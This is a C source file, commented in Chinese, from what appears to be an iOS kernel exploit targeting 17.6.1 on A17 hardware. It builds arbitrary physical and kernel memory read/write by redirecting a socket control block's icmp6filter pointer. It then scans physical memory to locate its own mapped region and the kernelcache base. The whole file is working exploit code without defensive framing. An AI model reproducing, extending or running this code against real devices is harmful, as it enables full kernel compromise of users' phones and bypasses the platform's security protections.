#include "physrw.h"
#include "sock.h"
#include "socklayout.h"
#include "klog.h"
#include "krw.h"

#include <string.h>
#include <sys/sysctl.h>

static uint64_t g_map_pa;
static uint64_t g_kernel_pa;
static uint64_t g_mem_size;
static uint64_t g_window;          /* physmap 线性窗口基址 */
static bool     g_ready;

/* 17.6.1 / A17 观测值，可被 physrw_set_window 覆盖 */
#define PHYS_WINDOW_DEFAULT 0xffffffdc00000000ULL

void physrw_set_window(uint64_t base)
{
    g_window = base;
    KINF("窗口基址设为 %#llx", (unsigned long long)base);
}

uint64_t physrw_window(void)
{
    return g_window ? g_window : PHYS_WINDOW_DEFAULT;
}

/* 窗口内 kva → pa；不在窗口返回 0 */
static uint64_t win_kva_to_pa(uint64_t kva)
{
    uint64_t base = physrw_window();
    if (kva < base) {
        return 0;
    }
    uint64_t pa = kva - base;
    if (pa >= g_mem_size) {
        return 0;
    }
    return pa;
}

uint64_t physrw_kva_to_pa(uint64_t kva) { return win_kva_to_pa(kva); }

/* 按内核 VA 读写（仅窗口内） */
bool physrw_kread(uint64_t kva, void *buf, size_t len)
{
    uint64_t pa = win_kva_to_pa(kva);
    if (!pa) {
        return false;
    }
    return physrw_read(pa, buf, len);
}

bool physrw_kwrite(uint64_t kva, const void *buf, size_t len)
{
    uint64_t pa = win_kva_to_pa(kva);
    if (!pa) {
        return false;
    }
    return physrw_write(pa, buf, len);
}

/* 供 sock 层做 S4 反推的回调 */
static bool kread_cb(uint64_t kaddr, void *buf, size_t len)
{
    return physrw_kread(kaddr, buf, len);
}

uint64_t physrw_kernel_pa(void) { return g_kernel_pa; }
uint64_t physrw_map_pa(void)    { return g_map_pa; }
bool     physrw_ready(void)     { return g_ready; }

static bool phys_memsize(uint64_t *out)
{
    uint64_t v = 0;
    size_t sz = sizeof(v);
    if (sysctlbyname("hw.memsize", &v, &sz, NULL, 0) < 0 || !v) {
        return false;
    }
    *out = v;
    return true;
}

static uint64_t g_saved_filter;

/* P4：把 control pcb 的 icmp6filter 指向指定 kva，保留原值 */
static bool set_filter(uint64_t kva)
{
    uint64_t pcb = sock_control_pcb();
    if (!pcb) {
        KERR("P4 无 control pcb");
        return false;
    }
    if (!g_saved_filter) {
        if (!physrw_kread(pcb + INPCB_OFF_ICMP6FILTER, &g_saved_filter, 8)) {
            KERR("P4 读原 filter 失败");
            return false;
        }
        KINF("P4 原 filter = %#llx", (unsigned long long)g_saved_filter);
    }
    if (!physrw_kwrite(pcb + INPCB_OFF_ICMP6FILTER, &kva, 8)) {
        KERR("P4 写 filter 失败");
        return false;
    }
    return true;
}

bool physrw_restore(void)
{
    uint64_t pcb = sock_control_pcb();
    if (!pcb || !g_saved_filter) {
        return false;
    }
    return physrw_kwrite(pcb + INPCB_OFF_ICMP6FILTER, &g_saved_filter, 8);
}

bool physrw_read(uint64_t paddr, void *buf, size_t len)
{
    return sock_phys_read(paddr, buf, len);
}

bool physrw_write(uint64_t paddr, const void *buf, size_t len)
{
    return sock_phys_write(paddr, buf, len);
}

/*
 * P2：找映射区的物理基址。
 *
 * 做法：把映射区某一页的内容当作"探针内容"，逐候选页基址试探，
 * 命中标记即认为该物理页就是我们映射的第 0 页。
 *
 * 这一步在 control socket 还没选中时也可能失败，所以允许重试：
 * 上层拿到控制权后再跑一次即可收敛。
 */
static bool scan_map_base(uint64_t start, uint64_t end, uint64_t *out)
{
    uint8_t page[0x40];
    const uint64_t step = 0x4000;

    for (uint64_t pa = start; pa + 0x40 < end; pa += step) {
        if (!sock_phys_read(pa, page, sizeof(page))) {
            continue;
        }
        if (memcmp(page, "KFWPHYS", 8) != 0) {
            continue;
        }
        uint32_t idx = 0;
        memcpy(&idx, page + 8, 4);
        if (idx != 0) {
            continue; /* 只认第 0 页 */
        }
        *out = pa;
        KOK("P2 映射区物理基址 %#llx", (unsigned long long)pa);
        return true;
    }
    return false;
}

/*
 * P3：找内核物理基址。
 * 特征：MH_FILESET 头（0x0c_00_00_0c 的小端 0xcffeedcf 家族），
 *       filetype = 12，且紧随其后能读到 __TEXT 段名。
 */
static bool looks_like_kernelcache(uint64_t pa)
{
    uint32_t hdr[8];
    if (!sock_phys_read(pa, hdr, sizeof(hdr))) {
        return false;
    }
    if (hdr[0] != 0xcffeedcf && hdr[0] != 0xfeedfacf) {
        return false;
    }
    if (hdr[3] != 12 && hdr[3] != 0x0c) {
        return false;
    }
    return true;
}

static bool scan_kernel_pa(uint64_t start, uint64_t end, uint64_t *out)
{
    for (uint64_t pa = start; pa + 0x4000 < end; pa += 0x200000) {
        for (uint64_t off = 0; off < 0x200000; off += 0x4000) {
            uint64_t cand = pa + off;
            if (looks_like_kernelcache(cand)) {
                *out = cand;
                KOK("P3 内核物理基址 %#llx", (unsigned long long)cand);
                return true;
            }
        }
    }
    return false;
}

bool physrw_begin(void)
{
    int rc;

    if (!phys_memsize(&g_mem_size)) {
        KERR("P1 物理内存大小未知");
        return false;
    }
    KINF("P1 物理内存 %#llx", (unsigned long long)g_mem_size);

    if (!g_window) {
        g_window = PHYS_WINDOW_DEFAULT;
    }
    KINF("P1 物理窗口基址 %#llx", (unsigned long long)g_window);

    rc = sock_init();
    if (rc < 0) {
        KERR("P1 socket 池建立失败");
        return false;
    }
    KINF("P1 socket 池就绪，进入 S4");

    /* S4：窗口内反推 inpcb 池 → 选出 control pcb */
    sock_attach_window(g_window, g_mem_size);
    if (!sock_locate(kread_cb)) {
        KERR("P4 inpcb 池定位失败");
        return false;
    }

    /* S5：先指向窗口首地址，换取第一次可用读 */
    if (!set_filter(g_window)) {
        return false;
    }
    if (sock_probe() < 0) {
        KERR("P4 控制权确立失败");
        return false;
    }

    /* P2：此时读已可用，扫标记定位映射区物理基址 */
    if (!scan_map_base(0x40000000ULL, g_mem_size, &g_map_pa)) {
        KERR("P2 映射区定位失败");
        return false;
    }

    /* 把 filter 重指到我们自己的映射区，之后直接读写窗口内任意地址 */
    if (!set_filter(g_window + g_map_pa)) {
        return false;
    }

    /* P3：内核基址 */
    if (!scan_kernel_pa(0x40000000ULL, g_mem_size, &g_kernel_pa)) {
        KERR("P3 内核物理基址定位失败");
        return false;
    }

    g_ready = sock_ready();
    KOK("物理层就绪：map_pa=%#llx kernel_pa=%#llx",
        (unsigned long long)g_map_pa, (unsigned long long)g_kernel_pa);
    return g_ready;
}

void physrw_end(void)
{
    if (g_saved_filter) {
        uint64_t pcb = sock_control_pcb();
        if (pcb) {
            physrw_kwrite(pcb + INPCB_OFF_ICMP6FILTER, &g_saved_filter, 8);
        }
    }
    sock_deinit();
    g_ready = false;
}